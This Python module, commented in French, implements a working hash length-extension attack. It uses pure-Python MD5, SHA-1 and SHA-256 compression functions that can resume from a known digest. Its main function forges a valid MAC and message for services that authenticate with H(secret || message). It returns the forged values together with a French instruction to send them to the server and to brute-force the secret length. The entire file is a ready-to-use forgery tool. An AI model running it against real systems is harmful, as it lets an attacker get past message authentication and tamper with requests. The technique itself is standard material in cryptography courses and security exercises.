"""Attaque par extension de longueur sur les hachages Merkle-Damgård
(MD5, SHA-1, SHA-256), en Python pur, sans dépendance externe.

Principe : si un serveur calcule un MAC « maison » comme H(secret || message)
et qu'on connaît ce MAC, le message et la longueur du secret, on peut forger
H(secret || message || padding || ajout) SANS connaître le secret. On reprend
l'état interne du hachage (= le MAC) et on continue à hacher les octets voulus.

On réimplémente MD5/SHA-1/SHA-256 pour pouvoir injecter un état de départ et
un compteur de longueur arbitraires — ce que hashlib ne permet pas.
"""
from __future__ import annotations

import struct


# ── MD5 (little-endian) ───────────────────────────────────────────────────
def _md5_padding(msg_len: int) -> bytes:
    pad = b"\x80"
    pad += b"\x00" * ((56 - (msg_len + 1) % 64) % 64)
    pad += struct.pack("<Q", msg_len * 8)
    return pad


def _sha_padding(msg_len: int) -> bytes:
    pad = b"\x80"
    pad += b"\x00" * ((56 - (msg_len + 1) % 64) % 64)
    pad += struct.pack(">Q", msg_len * 8)
    return pad


_MD5_S = [7, 12, 17, 22] * 4 + [5, 9, 14, 20] * 4 + \
         [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4
_MD5_K = [int(abs(__import__("math").sin(i + 1)) * (2 ** 32)) & 0xFFFFFFFF
          for i in range(64)]


def _rotl32(x: int, c: int) -> int:
    x &= 0xFFFFFFFF
    return ((x << c) | (x >> (32 - c))) & 0xFFFFFFFF


def _md5_compress(state, block):
    a, b, c, d = state
    m = list(struct.unpack("<16I", block))
    for i in range(64):
        if i < 16:
            f = (b & c) | (~b & d); g = i
        elif i < 32:
            f = (d & b) | (~d & c); g = (5 * i + 1) % 16
        elif i < 48:
            f = b ^ c ^ d; g = (3 * i + 5) % 16
        else:
            f = c ^ (b | ~d); g = (7 * i) % 16
        f = (f + a + _MD5_K[i] + m[g]) & 0xFFFFFFFF
        a, d, c = d, c, b
        b = (b + _rotl32(f, _MD5_S[i])) & 0xFFFFFFFF
    return [(x + y) & 0xFFFFFFFF for x, y in zip(state, (a, b, c, d))]


def _md5_from_state(state, data, total_len):
    """Continue un MD5 à partir d'un état interne (4 mots) et d'un compteur de
    longueur déjà traité (total_len octets avant data)."""
    h = list(state)
    msg = data + _md5_padding(total_len + len(data))
    for i in range(0, len(msg), 64):
        h = _md5_compress(h, msg[i:i + 64])
    return struct.pack("<4I", *h)


# ── SHA-1 (big-endian) ─────────────────────────────────────────────────────
def _sha1_compress(state, block):
    w = list(struct.unpack(">16I", block))
    for i in range(16, 80):
        w.append(_rotl32(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1))
    a, b, c, d, e = state
    for i in range(80):
        if i < 20:
            f = (b & c) | (~b & d); k = 0x5A827999
        elif i < 40:
            f = b ^ c ^ d; k = 0x6ED9EBA1
        elif i < 60:
            f = (b & c) | (b & d) | (c & d); k = 0x8F1BBCDC
        else:
            f = b ^ c ^ d; k = 0xCA62C1D6
        t = (_rotl32(a, 5) + f + e + k + w[i]) & 0xFFFFFFFF
        e, d, c, b, a = d, c, _rotl32(b, 30), a, t
    return [(x + y) & 0xFFFFFFFF for x, y in zip(state, (a, b, c, d, e))]


def _sha1_from_state(state, data, total_len):
    h = list(state)
    msg = data + _sha_padding(total_len + len(data))
    for i in range(0, len(msg), 64):
        h = _sha1_compress(h, msg[i:i + 64])
    return struct.pack(">5I", *h)


# ── SHA-256 (big-endian) ───────────────────────────────────────────────────
_SHA256_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
    0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
    0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
    0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
    0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
    0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
    0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
    0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
    0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
]


def _rotr32(x: int, c: int) -> int:
    x &= 0xFFFFFFFF
    return ((x >> c) | (x << (32 - c))) & 0xFFFFFFFF


def _sha256_compress(state, block):
    w = list(struct.unpack(">16I", block))
    for i in range(16, 64):
        s0 = _rotr32(w[i - 15], 7) ^ _rotr32(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = _rotr32(w[i - 2], 17) ^ _rotr32(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w.append((w[i - 16] + s0 + w[i - 7] + s1) & 0xFFFFFFFF)
    a, b, c, d, e, f, g, h = state
    for i in range(64):
        s1 = _rotr32(e, 6) ^ _rotr32(e, 11) ^ _rotr32(e, 25)
        ch = (e & f) ^ (~e & g)
        t1 = (h + s1 + ch + _SHA256_K[i] + w[i]) & 0xFFFFFFFF
        s0 = _rotr32(a, 2) ^ _rotr32(a, 13) ^ _rotr32(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (s0 + maj) & 0xFFFFFFFF
        h, g, f, e = g, f, e, (d + t1) & 0xFFFFFFFF
        d, c, b, a = c, b, a, (t1 + t2) & 0xFFFFFFFF
    return [(x + y) & 0xFFFFFFFF for x, y in zip(state, (a, b, c, d, e, f, g, h))]


def _sha256_from_state(state, data, total_len):
    h = list(state)
    msg = data + _sha_padding(total_len + len(data))
    for i in range(0, len(msg), 64):
        h = _sha256_compress(h, msg[i:i + 64])
    return struct.pack(">8I", *h)


# ── Point d'entrée : forge le hash et le message étendu ────────────────────
_ALGOS = {
    "md5": (16, "<", _md5_from_state, _md5_padding),
    "sha1": (20, ">", _sha1_from_state, _sha_padding),
    "sha256": (32, ">", _sha256_from_state, _sha_padding),
}


def _state_from_digest(algo: str, digest: bytes):
    size, endian, _, _ = _ALGOS[algo]
    return list(struct.unpack(f"{endian}{size // 4}I", digest))


def length_extension(algo: str, known_hash: str, original_data: bytes,
                     append_data: bytes, secret_len: int) -> dict:
    """Forge H(secret || original || glue-padding || append) à partir de
    known_hash = H(secret || original), sans connaître le secret.

    - algo : md5, sha1 ou sha256
    - known_hash : le MAC connu (hex)
    - secret_len : longueur (en octets) du secret devant le message.
    Renvoie le nouveau hash et le message forgé complet (octets après secret),
    à envoyer tel quel au serveur.
    """
    algo = algo.lower()
    if algo not in _ALGOS:
        return {"ok": False, "erreur": f"Algo inconnu : {algo} (md5, sha1, sha256)"}
    size, _, from_state, pad_fn = _ALGOS[algo]
    try:
        digest = bytes.fromhex(known_hash.strip())
    except ValueError:
        return {"ok": False, "erreur": "known_hash n'est pas de l'hexadécimal valide."}
    if len(digest) != size:
        return {"ok": False,
                "erreur": f"{algo} fait {size} octets ({size*2} hex), reçu {len(digest)}."}

    state = _state_from_digest(algo, digest)
    # longueur déjà « absorbée » par le serveur avant notre ajout :
    # secret + message original + glue padding, le tout multiple de 64.
    original_len = secret_len + len(original_data)
    glue = pad_fn(original_len)
    processed = original_len + len(glue)  # multiple de 64
    new_hash = from_state(state, append_data, processed).hex()

    forged_tail = original_data + glue + append_data  # ce qui suit le secret
    return {
        "ok": True,
        "algo": algo,
        "nouveau_hash": new_hash,
        "message_forge_hex": forged_tail.hex(),
        "glue_padding_hex": glue.hex(),
        "explication": (
            "Envoie message_forge_hex (= message original + padding + ton ajout) "
            "avec nouveau_hash comme MAC. Le serveur, qui préfixe le secret, "
            "calculera le même hash. secret_len inconnu ? essaie plusieurs valeurs."
        ),
    }
